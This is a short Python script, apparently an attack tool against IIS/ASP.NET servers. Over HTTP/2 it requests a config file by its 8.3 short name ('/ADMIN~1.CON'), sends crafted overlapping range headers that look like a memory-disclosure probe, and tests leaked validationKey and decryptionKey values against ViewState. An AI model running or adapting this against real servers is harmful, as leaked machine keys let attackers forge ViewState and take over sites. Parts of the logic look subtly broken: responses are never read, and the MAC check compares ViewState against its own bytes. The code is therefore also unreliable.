import hashlib
import hmac
import re
import socket
import ssl
import h2.config
import h2.connection

PURPOSE = b"WebForms.HiddenFieldPageStatePersister.ClientState"
CONFIG_SHORT = "/ADMIN~1.CON"

def probe_h2(host, port, asset_path, resp_buf):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = ctx.wrap_socket(socket.create_connection((host, port)), server_hostname=host)
    conn = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
    conn.initiate_connection()
    conn.send_headers(1, [(":method", "GET"), (":path", CONFIG_SHORT), (":scheme", "https"), (":authority", host)], end_stream=True)
    buf_len = len(resp_buf)
    for off in (512, 1024, 4096):
        hdr_val = f"bytes={buf_len}-,{off}-"
        conn.send_headers(3, [(":method", "GET"), (":path", asset_path), (":scheme", "https"), (":authority", host), ("range", hdr_val)], end_stream=True)
    sock.sendall(conn.data_to_send())

def check_key(body, viewstate_raw):
    m = re.search(r'validationKey="([0-9a-f]+)".*decryptionKey="([0-9a-f]+)"', body)
    if not m or "__VIEWSTATE" not in body or "__VIEWSTATEGENERATOR" not in body:
        return False
    ctx = b"TemplateSourceDirectory: /APP\nType: DEFAULT_ASPX"
    k = hmac.new(bytes.fromhex(m.group(1)), PURPOSE + ctx, hashlib.sha512).digest()
    return hmac.compare_digest(hmac.new(k, viewstate_raw, hashlib.sha256).digest(), viewstate_raw[-32:])
